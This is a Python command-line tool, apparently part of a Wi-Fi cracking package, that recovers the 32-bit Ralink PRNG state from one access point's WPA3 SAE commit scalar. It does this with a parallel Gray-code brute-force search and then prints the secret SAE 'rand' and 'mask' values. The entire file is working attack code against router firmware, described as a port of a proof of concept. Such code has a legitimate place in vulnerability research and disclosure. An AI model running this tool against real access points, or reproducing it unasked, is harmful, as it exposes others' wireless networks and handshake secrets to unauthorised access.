"""Recover the 32-bit RandomByte LFSR state from one AP SAE commit scalar (group 19).

Port of mtpoc/sae_state_search.c: Gray-code walk, one basis-row XOR per state, then the scalar check.
"""

import argparse
import os
import sys
import time
from functools import partial
from multiprocessing import Pool

from wifit3.crack.prng import ralink_forward_stream

P256_ORDER = 0xFFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551
MASK_256 = (1 << 256) - 1
STATE_BITS = 32
TASK_BITS = 22
BLOCK_BITS = 16


def rand_and_mask(state: int) -> tuple[int, int]:
    stream = ralink_forward_stream(state, 64)
    return int.from_bytes(stream[:32], "big"), int.from_bytes(stream[32:], "big")


def scalar_of(rand: int, mask: int) -> int:
    """The C's candidate_is(): one conditional subtraction of r, truncated to 256 bits."""
    total = rand + mask
    if total >= P256_ORDER:
        total = (total - P256_ORDER) & MASK_256
    return total


ROWS = [rand_and_mask(1 << bit) for bit in range(STATE_BITS)]
BLOCK_ROWS = [ROWS[(index & -index).bit_length() - 1] for index in range(1, 1 << BLOCK_BITS)]


def search_task(task_index: int, sums: frozenset[int]) -> list[int]:
    first_index = task_index << TASK_BITS
    gray = first_index ^ (first_index >> 1)
    rand = 0
    mask = 0
    for bit in range(STATE_BITS):
        if (gray >> bit) & 1:
            rand ^= ROWS[bit][0]
            mask ^= ROWS[bit][1]
    states = []
    for block_index in range(first_index, first_index + (1 << TASK_BITS), 1 << BLOCK_BITS):
        if block_index != first_index:
            bit = (block_index & -block_index).bit_length() - 1
            rand ^= ROWS[bit][0]
            mask ^= ROWS[bit][1]
        if block_index != 0 and rand + mask in sums:
            states.append(block_index ^ (block_index >> 1))
        for offset, (rand_row, mask_row) in enumerate(BLOCK_ROWS, 1):
            rand ^= rand_row
            mask ^= mask_row
            if rand + mask in sums:
                index = block_index + offset
                states.append(index ^ (index >> 1))
    return states


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--scalar", required=True, help="AP commit scalar, 64 hex digits")
    parser.add_argument("--threads", type=int, default=os.cpu_count() or 1)
    parser.add_argument("--all", action="store_true", help="keep searching after the first match")
    args = parser.parse_args()
    scalar_hex = args.scalar.removeprefix("0x").removeprefix("0X")
    if len(scalar_hex) != 64:
        parser.error("--scalar needs 64 hex digits")
    scalar = int(scalar_hex, 16)

    # rand + mask values that candidate_is() maps to this scalar
    sums = {scalar + P256_ORDER, scalar + P256_ORDER + (1 << 256)}
    if scalar < P256_ORDER:
        sums.add(scalar)

    task_count = 1 << (STATE_BITS - TASK_BITS)
    started = time.monotonic()
    matches = 0
    done_tasks = 0
    with Pool(args.threads) as pool:
        for states in pool.imap_unordered(partial(search_task, sums=frozenset(sums)), range(task_count)):
            done_tasks += 1
            for state in states:
                rand, mask = rand_and_mask(state)
                if scalar_of(rand, mask) != scalar:
                    sys.exit(f"0x{state:08x} hit the search but fails re-verification")
                print(f"FOUND 0x{state:08x}")
                print(f"rand {rand:064x}")
                print(f"mask {mask:064x}", flush=True)
                matches += 1
            if matches and not args.all:
                pool.terminate()
                break
    elapsed = time.monotonic() - started
    searched = done_tasks << TASK_BITS
    print(f"searched {searched} states in {elapsed:.1f} s ({searched / elapsed / 1e6:.1f} Mstates/s), "
          f"{matches} match(es)", file=sys.stderr)
    sys.exit(0 if matches else 2)


if __name__ == "__main__":
    main()
